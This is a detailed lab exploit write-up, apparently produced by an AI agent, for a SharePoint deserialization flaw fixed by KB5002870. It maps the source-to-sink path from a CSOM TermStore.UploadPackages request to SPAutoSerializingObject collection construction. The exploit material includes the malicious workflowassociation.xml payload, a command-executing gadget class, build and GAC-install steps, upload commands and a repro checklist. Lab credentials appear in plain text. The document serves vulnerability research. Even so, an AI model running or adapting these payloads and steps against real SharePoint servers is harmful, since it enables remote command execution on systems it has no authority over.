# SharePoint KB5002854 → KB5002870: SPAutoSerializingObject IList/ICollection deserialize sink write-up

> Scope: lab `http://sp01`, account `sp19\sp_farm:Windows1`, patch-pair local decompile trees `KB5002854_DLL_decompiled` and `KB5002870_DLL_decompiled`.  
> CVE mapping: not asserted. The analysis is patch/sink based because the exact public CVE behind this diff was not identified with confidence.

## 1. TL;DR

KB5002870 patches `Microsoft.SharePoint.Administration.SPAutoSerializingObject.DeserializeBasicObject()` by adding type allowlist validation before deserializing arbitrary `IList` / `ICollection<int|string|Guid>` implementations. In the vulnerable build, XML state can name an arbitrary collection type; SharePoint resolves it with `Type.GetType()`, invokes a **public parameterless constructor**, then calls `Add(...)` for attacker-controlled child values.

The reachable network source in this lab is CSOM:

```text
POST /_vti_bin/client.svc/ProcessQuery
  -> TaxonomySession.GetTaxonomySession
  -> TaxonomySession.GetDefaultKeywordsTermStore
  -> TermStore.UploadPackages(packageId, stream, farmVersion, siteCompatibilityLevel)
```

The controlled `stream` is a Taxonomy Content Type Sync CAB. If the CAB contains `workflowassociation.xml`, SharePoint imports each `<WorkflowAssociation>` through:

```text
SubscriberImport.LoadWorkflowAssociation
  -> SPWorkflowAssociation.ImportFromXml
  -> SPWorkflowAssociation.Load
  -> SPAutoSerializingObject.SetStateXml
  -> SPAutoSerializingObject.DeserializeBasicObject
  -> InvokeEmptyConstructor(type)
  -> IList.Add(child)
```

Final lab exploit used a strong-named custom `IList` gadget installed in GAC:

```text
Codex.SharePoint.DeserializeGadget.ExecStringList.Add(string)
  -> whoami.exe
  -> File.WriteAllText("C:\tmp\pwned.txt", stdout)
```

Verified result:

```text
C:\tmp\pwned.txt => sp19\sp_services
```

---

## 2. Runtime / patch evidence

### 2.1 Runtime build is vulnerable in lab

Reflection against the lab's loaded SharePoint assembly:

```text
SharePointAssembly=Microsoft.SharePoint, Version=16.0.0.0, Culture=neutral, PublicKeyToken=71e9bce111e9429c
Location=C:\Windows\Microsoft.Net\assembly\GAC_MSIL\Microsoft.SharePoint\v4.0_16.0.0.0__71e9bce111e9429c\Microsoft.SharePoint.dll
FileVersion=16.0.10417.20114
ValidateIListType=False
ValidateICollectionType=False
```

So the lab runtime does **not** contain the KB5002870 validators.

### 2.2 What changed in KB5002870

`diff.clean.patch` shows the meaningful security delta:

```diff
 else if (IsTypeIList(type))
 {
+    ValidateIListType(type);
     IList list = (IList)InvokeEmptyConstructor(type);
     for (...) list.Add(DeserializeBasicObject(...));
 }
 else if (IsTypeICollection(type, typeof(int)))
 {
+    ValidateICollectionType(type);
     ICollection<int> collection = InvokeEmptyConstructor(type) as ICollection<int>;
     ... collection.Add(...);
 }
 else if (IsTypeICollection(type, typeof(string)))
 {
+    ValidateICollectionType(type);
     ICollection<string> collection2 = InvokeEmptyConstructor(type) as ICollection<string>;
     ... collection2.Add(...);
 }
 else if (IsTypeICollection(type, typeof(Guid)))
 {
+    ValidateICollectionType(type);
     ICollection<Guid> collection3 = InvokeEmptyConstructor(type) as ICollection<Guid>;
     ... collection3.Add(...);
 }
```

Patched code adds:

```csharp
internal static void ValidateIListType(Type type)
{
    if (!SPUtility.IsAllowedIListType(type))
        throw new InvalidOperationException(...);
}

internal static void ValidateICollectionType(Type type)
{
    if (!SPUtility.IsAllowedICollectionType(type))
        throw new InvalidOperationException(...);
}
```

The new `SPUtility` allowlist accepts only safe generic collection families, arrays, safe SharePoint assemblies, or farm-configured allowed types:

```csharp
safeIListTypes = { typeof(ArrayList), typeof(List<>), typeof(Collection<>) };
safeICollectionTypes = {
  typeof(List<>), typeof(Collection<>), typeof(HashSet<>), typeof(SortedSet<>),
  typeof(HashSet<string>), typeof(HashSet<Guid>), typeof(SortedSet<string>),
  typeof(HashSet<int>), typeof(SortedSet<Guid>), typeof(SortedSet<int>)
};
```

This is strong evidence that the vulnerable sink is arbitrary collection type materialization in `SPAutoSerializingObject`, not normal XML parsing alone.

---

## 3. Sink là gì?

### 3.1 Primary sink: arbitrary collection constructor + `Add`

File:

```text
KB5002854_DLL_decompiled/Microsoft/SharePoint/Administration/SPAutoSerializingObject.cs
```

Vulnerable branch:

```csharp
else if (IsTypeIList(type))
{
    int count3 = xmlValue.ChildNodes.Count;
    IList list = (IList)InvokeEmptyConstructor(type);
    for (int k = 0; k < count3; k++)
    {
        list.Add(DeserializeBasicObject((XmlElement)xmlValue.ChildNodes[k], isMerge, bResolveMissingTypes));
    }
    obj = list;
}
```

Equivalent branches exist for `ICollection<int>`, `ICollection<string>`, and `ICollection<Guid>`.

Constructor invocation sink:

```csharp
private object InvokeEmptyConstructor(Type type)
{
    ConstructorInfo constructor = type.GetConstructor(new Type[0]);
    if (constructor == null)
        throw new MissingMethodException(...);
    return constructor.Invoke(new object[0]);
}
```

Important constraints:

- `type` is resolved from attacker-controlled XML attribute `type="..."`.
- Type must be loadable by `Type.GetType(...)` in the SharePoint worker process.
- Type must implement one of the reachable collection interfaces.
- Type must have a **public parameterless constructor**.
- Child objects are produced by the same deserializer, so primitive/string/Guid/Uri/array/SPAutoSerializingObject/collection children are realistic.
- On old build, there is no `IList` / `ICollection` type allowlist.

### 3.2 Command/file sink in final lab gadget

The final lab gadget intentionally provides the side effect missing from in-box safe collections:

```csharp
public sealed class ExecStringList : IList, ICollection<string>
{
    public ExecStringList() { }

    public int Add(object value)
    {
        string cmd = value == null ? String.Empty : Convert.ToString(value);
        Run(cmd);
        return _items.Add(value);
    }
}
```

For the requested proof, `Run()` executes `whoami.exe` and writes output to `C:\tmp\pwned.txt`. Generic command mode uses `cmd.exe /c ...`.

Source file:

```text
tools/Codex.SharePoint.DeserializeGadget.cs
```

Compiled artifact:

```text
artifacts/Codex.SharePoint.DeserializeGadget.dll
Codex.SharePoint.DeserializeGadget, Version=0.0.0.0, PublicKeyToken=aea88760e6e8cc7a
```

---

## 4. Trace back: tìm source từ sink như thế nào?

The practical trace-back method was:

1. Start at the patch diff. New validators surround `IList` / `ICollection` deserialization in `SPAutoSerializingObject.DeserializeBasicObject` and `DeserializeBasicObjectNew`, so this is the candidate sink.
2. Identify who feeds attacker-controllable XML into `SPAutoSerializingObject.SetStateXml`.
3. Search for classes extending `SPAutoSerializingObject` and import methods. `SPWorkflowAssociation` is a useful target because it has `ImportFromXml()` and uses the inherited state loader.
4. Trace xrefs upward from `SPWorkflowAssociation.ImportFromXml`.
5. Confirm at runtime with dnSpy breakpoint/hook on `SPAutoSerializingObject.InvokeEmptyConstructor`.


Practical local searches used during trace-back:

```bash
# Find the patched sink and new validators
grep -n "ValidateIListType\|ValidateICollectionType\|InvokeEmptyConstructor\|DeserializeBasicObject" diff.clean.patch

# Follow static source/xref candidates in decompiled code
rg -n "ImportFromXml|LoadWorkflowAssociation|ImportWorkflowAssociations|workflowassociation.xml|UploadPackages" \
  KB5002854_DLL_decompiled/Microsoft/SharePoint
```

Runtime dnSpy validation used a breakpoint/hook on:

```text
Microsoft.SharePoint.Administration.SPAutoSerializingObject::InvokeEmptyConstructor
MethodDef token: 0x06001E39
```

Confirmed runtime call stack in the lab:

```text
ClientRequestService::ProcessQuery
ClientRequestServiceImpl::ProcessQuery
ClientMethodsProcessor::Process
TermStore::UploadPackages
HybridContentTypeUtility::ImportPackage
SPSecurity::RunWithElevatedPrivileges
HybridContentTypeUtility::<ImportPackage>b__2
SubscriberImport::Import
SubscriberImport::ImportContentType
SubscriberImport::ImportWorkflowAssociations
SubscriberImport::ImportWorkflowAssociation
SubscriberImport::LoadWorkflowAssociation
SPWorkflowAssociation::ImportFromXml
SPWorkflowAssociation::Load
SPAutoSerializingObject::SetStateXml
SPAutoSerializingObject::DeserializeBasicObject
SPAutoSerializingObject::InvokeEmptyConstructor
```

Useful method tokens observed with dnSpy:

```text
0x06001E39 Microsoft.SharePoint.Administration.SPAutoSerializingObject::InvokeEmptyConstructor
0x06001E37 Microsoft.SharePoint.Administration.SPAutoSerializingObject::DeserializeBasicObject
0x06001E31 Microsoft.SharePoint.Administration.SPAutoSerializingObject::SetStateXml
0x060174AC Microsoft.SharePoint.Workflow.SPWorkflowAssociation::Load
0x060174A8 Microsoft.SharePoint.Workflow.SPWorkflowAssociation::ImportFromXml
0x060001CC Microsoft.SharePoint.Taxonomy.ContentTypeSync.Internal.SubscriberImport::LoadWorkflowAssociation
0x060001CB Microsoft.SharePoint.Taxonomy.ContentTypeSync.Internal.SubscriberImport::ImportWorkflowAssociation
0x060001CA Microsoft.SharePoint.Taxonomy.ContentTypeSync.Internal.SubscriberImport::ImportWorkflowAssociations
0x060001D2 Microsoft.SharePoint.Taxonomy.ContentTypeSync.Internal.SubscriberImport::ImportContentType
0x060001C5 Microsoft.SharePoint.Taxonomy.ContentTypeSync.Internal.SubscriberImport::Import
0x06001308 Microsoft.SharePoint.Taxonomy.Hybrid.HybridContentTypeUtility::<ImportPackage>b__2
0x06000ED9 Microsoft.SharePoint.Taxonomy.Hybrid.HybridContentTypeUtility::ImportPackage
0x06000D92 Microsoft.SharePoint.Taxonomy.TermStore::UploadPackages
```

A benign probe before the final gadget used:

```xml
<fld name="m_updatedProp" type="System.Collections.Specialized.StringCollection, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089">
  <sFld type="String">x</sFld>
</fld>
```

At the breakpoint, dnSpy showed the `type.FullName` as `System.Collections.Specialized.StringCollection`, proving attacker-selected collection types reach `InvokeEmptyConstructor`.

---

## 5. Tìm endpoint map với source như thế nào?

### 5.1 Source method is CSOM-callable

File:

```text
KB5002854_DLL_decompiled/Microsoft/SharePoint/Taxonomy/TermStore.cs
```

`TermStore` is exposed to non-REST CSOM:

```csharp
[ClientCallableType(ServerTypeId = "9D8A8884-B1DC-4dbc-81C5-DDEA8AD3184C", ...,
    ClientLibraryTargets = ClientLibraryTargets.NonRESTful)]
public sealed class TermStore
```

The package upload source is also CSOM-callable:

```csharp
[ClientCallableMethod(ClientLibraryTargets = ClientLibraryTargets.NonRESTful)]
public void UploadPackages(string packageId, Stream stream, string farmVersion, int siteCompatibilityLevel)
{
    HybridContentTypeUtility.ImportPackage(packageId, stream, session, SPContext.Current.Site);
}
```

`TaxonomySession` gives an object path to a `TermStore`:

```csharp
[ClientCallableType(ServerTypeId = "981CBC68-9EDC-4f8d-872F-71146FCBB84F", ...)]
public sealed class TaxonomySession

[ClientCallableMethod(Name = "GetTaxonomySession", ReturnObjectIdentity = true, ...)]
internal static TaxonomySession GetTaxonomySessionCsom()

[ClientCallableMethod(Name = "GetDefaultKeywordsTermStore", ReturnObjectIdentity = true, ...)]
internal TermStore GetDefaultKeywordsTermStoreCsom()
```

### 5.2 HTTP endpoint

CSOM non-REST calls are sent to:

```text
POST http://sp01/_vti_bin/client.svc/ProcessQuery
```

The request needs a form digest from:

```text
POST http://sp01/_api/contextinfo
```

`tools/build_upload_taxpkg.py` builds this CSOM object path:

```xml
<Request ... xmlns="http://schemas.microsoft.com/sharepoint/clientquery/2009">
  <Actions>
    <ObjectPath Id="1" ObjectPathId="1" />
    <ObjectPath Id="2" ObjectPathId="2" />
    <Method Name="UploadPackages" Id="3" ObjectPathId="2">
      <Parameters>
        <Parameter Type="String">0x01004328AA7668D9B24EBF948AA53A40A25D</Parameter>
        <Parameter Type="Binary"><Include href="cid:http://sharepoint.microsoft.com/4" /></Parameter>
        <Parameter Type="String"></Parameter>
        <Parameter Type="Int32">0</Parameter>
      </Parameters>
    </Method>
  </Actions>
  <ObjectPaths>
    <StaticMethod Id="1" TypeId="{981cbc68-9edc-4f8d-872f-71146fcbb84f}" Name="GetTaxonomySession" />
    <Method Id="2" ParentId="1" Name="GetDefaultKeywordsTermStore" />
  </ObjectPaths>
</Request>
```

The binary parameter is sent as `multipart/related` XOP with content ID:

```text
Content-ID: <http://sharepoint.microsoft.com/4>
Content-Type: application/octet-stream

<CAB bytes>
```

---

## 6. Đầu vào người dùng kiểm soát là gì?

The attacker controls several fields, but the decisive one is the uploaded CAB stream.

### 6.1 CSOM request fields

Controlled over HTTP:

- `packageId`: first `UploadPackages` parameter. In the working exploit this is the content type ID from the skeleton: `0x01004328AA7668D9B24EBF948AA53A40A25D`.
- `stream`: multipart binary content; this is the CAB package.
- `farmVersion`: empty string in the exploit.
- `siteCompatibilityLevel`: `0` in the exploit.

### 6.2 CAB package fields

The uploaded CAB contains a normal SharePoint deployment skeleton plus `workflowassociation.xml`.

Working artifact:

```text
artifacts/final_pwned.cab
```

Core files:

```text
ExportSettings.xml
Manifest.xml
manifest1.xml
Requirements.xml
RootObjectMap.xml
SystemData.xml
UserGroup.xml
workflowassociation.xml
```

`ContentTypeInfo.LoadWorkflowAssociations()` explicitly reads the attacker-controlled file:

```csharp
string text = Path.Combine(folderPath, "workflowassociation.xml");
...
if (xmlTextReader.NodeType == XmlNodeType.Element && xmlTextReader.Name.Equals("WorkflowAssociation", ...))
{
    WorkflowAssociations.Add(xmlTextReader.ReadInnerXml());
}
```

### 6.3 XML fields reaching the sink

Final `workflowassociation.xml`:

```xml
<?xml version="1.0" encoding="utf-8"?>
<WorkflowAssociations>
  <WorkflowAssociation>
    <object type="Microsoft.SharePoint.Workflow.SPWorkflowAssociation, Microsoft.SharePoint, Version=16.0.0.0, Culture=neutral, PublicKeyToken=71e9bce111e9429c">
      <fld name="m_updatedProp" type="Codex.SharePoint.DeserializeGadget.ExecStringList, Codex.SharePoint.DeserializeGadget, Version=0.0.0.0, Culture=neutral, PublicKeyToken=aea88760e6e8cc7a">
        <sFld type="String">mkdir C:\tmp 2&gt;nul &amp; whoami &gt; C:\tmp\pwned.txt</sFld>
      </fld>
    </object>
  </WorkflowAssociation>
</WorkflowAssociations>
```

Controlled values:

- `<fld type="...">`: selects the collection/gadget type loaded by `Type.GetType()`.
- `<sFld type="String">...</sFld>`: becomes the argument to `IList.Add` / `ICollection<string>.Add`.
- `name="m_updatedProp"`: chosen because it is a persisted field name expected during SPWorkflowAssociation state load; the gadget side effect happens before later workflow validation fails.

The later response often contains `ErrorMessage:"baseId"`. This is post-sink validation because the workflow association is intentionally minimal; the gadget already ran before the exception.

---

## 7. Gadget chain đầy đủ

### 7.1 Network-to-deserialize chain

```text
HTTP NTLM POST /_vti_bin/client.svc/ProcessQuery
  CSOM StaticMethod TaxonomySession.GetTaxonomySession
  CSOM Method GetDefaultKeywordsTermStore
  CSOM Method TermStore.UploadPackages(packageId, binary CAB, "", 0)
    -> TermStore.UploadPackages
      -> HybridContentTypeUtility.ImportPackage(packageId, stream, session, SPContext.Current.Site)
        -> save stream to temp CAB under elevated privileges
        -> SubscriberImport.Import(packageInfo, ref needToMarkSiteHavingExpirationPolicy)
          -> SubscriberImport.ImportContentType(package)
            -> PrimeImport(... isContentType: true)
              -> SPImport.Run() imports the deployment skeleton
            -> ContentTypeInfo.LoadWorkflowAssociations(folderPath)
              -> read workflowassociation.xml
              -> WorkflowAssociations.Add(ReadInnerXml())
            -> SubscriberImport.ImportWorkflowAssociations(package.ContentTypeInfo)
              -> ImportWorkflowAssociation(workflowAssociationXml, contentType, out name)
                -> LoadWorkflowAssociation(workflowAssociationXml, out templateExists)
                  -> SPWorkflowAssociation.ImportFromXml(RootWeb, workflowAssociationXml)
                    -> new SPWorkflowAssociation()
                    -> SPWorkflowAssociation.Load(XmlTextReader)
                      -> SPAutoSerializingObject.SetStateXml(...)
                        -> SPAutoSerializingObject.DeserializeBasicObject(<fld ...>)
                          -> Type.GetType(fld@type)
                          -> IsTypeIList(type) == true
                          -> InvokeEmptyConstructor(type)
                          -> list.Add(DeserializeBasicObject(<sFld type="String">cmd</sFld>))
```

### 7.2 Lab command gadget chain

```text
<fld type="Codex.SharePoint.DeserializeGadget.ExecStringList, ...">
  <sFld type="String">mkdir C:\tmp 2>nul & whoami > C:\tmp\pwned.txt</sFld>
</fld>

SPAutoSerializingObject.DeserializeBasicObject
  -> InvokeEmptyConstructor(typeof(ExecStringList))
  -> ExecStringList::.ctor()
  -> ExecStringList.Add("mkdir C:\tmp 2>nul & whoami > C:\tmp\pwned.txt")
  -> ExecStringList.Run(...)
  -> C:\Windows\System32\whoami.exe
  -> File.WriteAllText("C:\tmp\pwned.txt", stdout)
```

Why use custom gadget?

- The patch tells us the primitive is arbitrary `IList`/`ICollection` materialization.
- A reflection/IL scan of in-box public-default-ctor collection candidates did not reveal a reliable public constructor + `Add(string/object)` chain to `Process.Start` / file write.
- The lab permits configuration, so the final exploit installs a controlled strong-named gadget in GAC to prove end-to-end exploitability of the SharePoint source→sink.
- On a real no-config target, the same deserialization primitive would require a pre-existing gadget type loadable in that farm, or a different primitive to stage such a type.

---

## 8. Build exploit: components required

### 8.1 Existing workspace artifacts

```text
artifacts/exported_skeleton.cab                 # valid SharePoint-exported content type package skeleton
artifacts/final_pwned.cab                       # final CAB with workflowassociation.xml payload
artifacts/Codex.SharePoint.DeserializeGadget.dll # strong-named lab gadget DLL
artifacts/codex_gadget.snk                      # strong-name key for reproducible DLL rebuild

tools/build_upload_taxpkg.py                    # CSOM uploader + CAB injection helper
tools/Codex.SharePoint.DeserializeGadget.cs     # lab gadget source
tools/install_gadget_gac.ps1                    # GAC install + app-pool recycle helper
```

Hashes:

```text
SHA256 artifacts/codex_gadget.snk                       4ce2749d240da92a41a052ebcdbe9b7433f5516225ee342b8157d96417a0aa60
SHA256 artifacts/Codex.SharePoint.DeserializeGadget.dll 341d90551479f4ebf7928519b6f7f81136688e756d1f7107b2389bdc737e88c2
SHA256 artifacts/final_pwned.cab                        171dec90f4091b05451fe436d1828c40f2491527194387c1db94805fe7f588be
```

### 8.2 Build / install gadget in lab

If the lab resets, copy the DLL to the SharePoint host and install it in GAC.

Example using the existing SSH helper:

```bash
/tmp/sp_scp_to_admin.sh artifacts/Codex.SharePoint.DeserializeGadget.dll 'C:/tmp/Codex.SharePoint.DeserializeGadget.dll'
/tmp/sp_scp_to_admin.sh tools/install_gadget_gac.ps1 'C:/tmp/install_gadget_gac.ps1'
/tmp/sp_ssh_cmd.sh 'powershell -NoProfile -ExecutionPolicy Bypass -File C:\tmp\install_gadget_gac.ps1 -Dll C:\tmp\Codex.SharePoint.DeserializeGadget.dll -WebAppPool "SharePoint - 80"'
```

Expected assembly identity:

```text
Codex.SharePoint.DeserializeGadget, Version=0.0.0.0, Culture=neutral, PublicKeyToken=aea88760e6e8cc7a
```

If rebuilding from source on the Windows host:

```powershell
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe `
  /nologo /target:library `
  /keyfile:C:\tmp\codex_gadget.snk `
  /out:C:\tmp\Codex.SharePoint.DeserializeGadget.dll `
  C:\tmp\Codex.SharePoint.DeserializeGadget.cs

powershell -NoProfile -ExecutionPolicy Bypass -File C:\tmp\install_gadget_gac.ps1 `
  -Dll C:\tmp\Codex.SharePoint.DeserializeGadget.dll `
  -WebAppPool 'SharePoint - 80'
```

If using a different key/token, update `--gadget-type` or `EXEC_GADGET_TYPE` in `tools/build_upload_taxpkg.py` and regenerate the CAB.

### 8.3 Build final CAB

The final CAB can be regenerated from the exported skeleton:

```bash
python3 tools/build_upload_taxpkg.py upload \
  --base http://sp01 \
  --user 'sp19\sp_farm' \
  --password Windows1 \
  --cab artifacts/exported_skeleton.cab \
  --inject-workflow \
  --exec-cmd 'mkdir C:\tmp 2>nul & whoami > C:\tmp\pwned.txt' \
  --timeout 600 \
  --print-bytes 3000
```

This command both injects `workflowassociation.xml` and uploads. To create only a reusable CAB without uploading, use the helper function directly:

```bash
python3 - <<'PY'
import pathlib, shutil
from tools.build_upload_taxpkg import inject_workflow_into_cab, EXEC_GADGET_TYPE
cmd = r'mkdir C:\\tmp 2>nul & whoami > C:\\tmp\\pwned.txt'
outdir = str(pathlib.Path('artifacts').resolve())
work, cab, ctid, name = inject_workflow_into_cab(
    'artifacts/exported_skeleton.cab',
    outdir,
    gadget_type=EXEC_GADGET_TYPE,
    child_value=cmd,
)
shutil.copy2(cab, 'artifacts/final_pwned.cab')
print(cab, ctid, name)
PY
```

Output artifact:

```text
artifacts/final_pwned.cab
```

The important payload type is:

```text
Codex.SharePoint.DeserializeGadget.ExecStringList, Codex.SharePoint.DeserializeGadget, Version=0.0.0.0, Culture=neutral, PublicKeyToken=aea88760e6e8cc7a
```

### 8.4 Run final exploit

```bash
python3 tools/build_upload_taxpkg.py upload \
  --base http://sp01 \
  --user 'sp19\sp_farm' \
  --password Windows1 \
  --cab artifacts/final_pwned.cab \
  --ctid 0x01004328AA7668D9B24EBF948AA53A40A25D \
  --timeout 600 \
  --print-bytes 1200
```

Typical HTTP result:

```json
{
  "ErrorInfo": {
    "ErrorMessage": "baseId",
    "ErrorCode": -2147024809,
    "ErrorTypeName": "System.ArgumentException"
  }
}
```

This error is expected for the minimal workflow association. It happens after the deserialization side effect.

### 8.5 Verify

```bash
/tmp/sp_ssh_cmd.sh 'cmd /c echo ===pwned=== & type C:\tmp\pwned.txt 2>&1 & echo ===log=== & type C:\tmp\gadget.log 2>&1'
```

Observed:

```text
===pwned===
sp19\sp_services
===log===
2026-06-05T11:10:03.3577820Z ExecStringList.Add cmd=mkdir C:\tmp 2>nul & whoami > C:\tmp\pwned.txt
2026-06-05T11:10:04.0608847Z whoami.exe exit=0 out=C:\tmp\pwned.txt
```

---

## 9. Cấu hình / config cần để exploit trong lab

### 9.1 Authentication / target

```text
Base URL: http://sp01
Endpoint: /_vti_bin/client.svc/ProcessQuery
Digest endpoint: /_api/contextinfo
Auth: NTLM
User: sp19\sp_farm
Password: Windows1
```

The request ran in IIS as app pool/service identity:

```text
sp19\sp_services
```

### 9.2 Taxonomy / Content Type Sync prerequisites

Required for this specific source path:

- Managed Metadata / Taxonomy service available.
- `TaxonomySession.GetTaxonomySession` callable by authenticated user.
- A default term store returned by `GetDefaultKeywordsTermStore` or `GetDefaultSiteCollectionTermStore`.
- `TermStore.UploadPackages` callable.
- Uploaded package must be a valid enough Content Type Sync / SharePoint deployment package:
  - real `manifest1.xml`
  - matching content type ID (`--ctid`)
  - deployment metadata files (`SystemData.xml`, `Manifest.xml`, `RootObjectMap.xml`, etc.)
  - optional but attacker-controlled `workflowassociation.xml`

The working skeleton was exported from the lab and saved as:

```text
artifacts/exported_skeleton.cab
ContentTypeId = 0x01004328AA7668D9B24EBF948AA53A40A25D
Name          = CodexExportCT_4d479179
```

### 9.3 Lab WCF / IIS memory config

The lab needed WCF activation low-memory guard disabled, otherwise service activation could fail under constrained memory. Current config contains:

```text
C:\inetpub\wwwroot\wss\VirtualDirectories\sp0180\web.config:
  <serviceHostingEnvironment aspNetCompatibilityEnabled="true" minFreeMemoryPercentageToActivateService="0" />

C:\Program Files\Common Files\microsoft shared\Web Server Extensions\16\WebServices\SecurityToken\web.config:
  <serviceHostingEnvironment minFreeMemoryPercentageToActivateService="0" />

C:\Program Files\Microsoft Office Servers\16.0\WebServices\Metadata\web.config:
  <serviceHostingEnvironment minFreeMemoryPercentageToActivateService="0" />
```

Relevant app pools recycled after config/gadget changes:

```text
SecurityTokenServiceApplicationPool
SharePoint Service Applications
SharePoint - 80
```

For the final gadget only `SharePoint - 80` must be recycled after GAC install.

### 9.4 Gadget availability

For this final lab exploit:

- `Codex.SharePoint.DeserializeGadget.dll` must be loadable by `w3wp.exe`.
- It was installed in GAC because loading from webapp `bin` led to a command-spawn access failure during testing.
- The XML type name must include the matching assembly public key token:

```text
Codex.SharePoint.DeserializeGadget.ExecStringList,
Codex.SharePoint.DeserializeGadget,
Version=0.0.0.0,
Culture=neutral,
PublicKeyToken=aea88760e6e8cc7a
```

### 9.5 Patch state / allowlist implications

- Vulnerable lab build: `ValidateIListType=False`, `ValidateICollectionType=False`.
- Patched KB5002870 build: arbitrary collection gadgets are blocked by `SPUtility.IsAllowedIListType` / `SPUtility.IsAllowedICollectionType` unless the type is safe, in a safe assembly, or farm-allowlisted.
- Therefore, this exact custom gadget chain is a lab reproduction chain for the unpatched sink. On a patched target, it should fail before constructor invocation unless the type is allowed.

---

## 10. Repro checklist

1. Verify vulnerable runtime:

   ```powershell
   [void][Reflection.Assembly]::Load('Microsoft.SharePoint, Version=16.0.0.0, Culture=neutral, PublicKeyToken=71e9bce111e9429c')
   $t=[Microsoft.SharePoint.Administration.SPAutoSerializingObject]
   [bool]$t.GetMethod('ValidateIListType',[Reflection.BindingFlags]'NonPublic,Static')
   [bool]$t.GetMethod('ValidateICollectionType',[Reflection.BindingFlags]'NonPublic,Static')
   ```

   Expected vulnerable values: both `False`.

2. Ensure gadget in GAC and recycle `SharePoint - 80`.
3. Confirm `artifacts/final_pwned.cab` contains `workflowassociation.xml` with the gadget type.
4. Run final upload command.
5. Ignore post-sink `baseId` response if `C:\tmp\pwned.txt` exists.
6. Verify `C:\tmp\pwned.txt` contains `sp19\sp_services`.

---

## 11. Notes on in-box gadget hunting

A quick candidate search focused on public-default-ctor types implementing:

```text
System.Collections.IList
System.Collections.Generic.ICollection<int>
System.Collections.Generic.ICollection<string>
System.Collections.Generic.ICollection<Guid>
```

and checked constructors / `Add` methods for direct or shallow transitive references to:

```text
System.Diagnostics.Process.Start
System.IO.File.WriteAllText / AppendAllText
System.Reflection.Assembly.Load / LoadFrom
BinaryFormatter / LosFormatter / ObjectStateFormatter / XamlReader
SPAdministrationServiceUtilities.RunCommand
```

No reliable in-box command/file-write gadget was confirmed in the available lab assemblies. The final exploit therefore uses a deliberately installed lab gadget to demonstrate the vulnerable source-to-sink execution path and command-output write requested by the task.
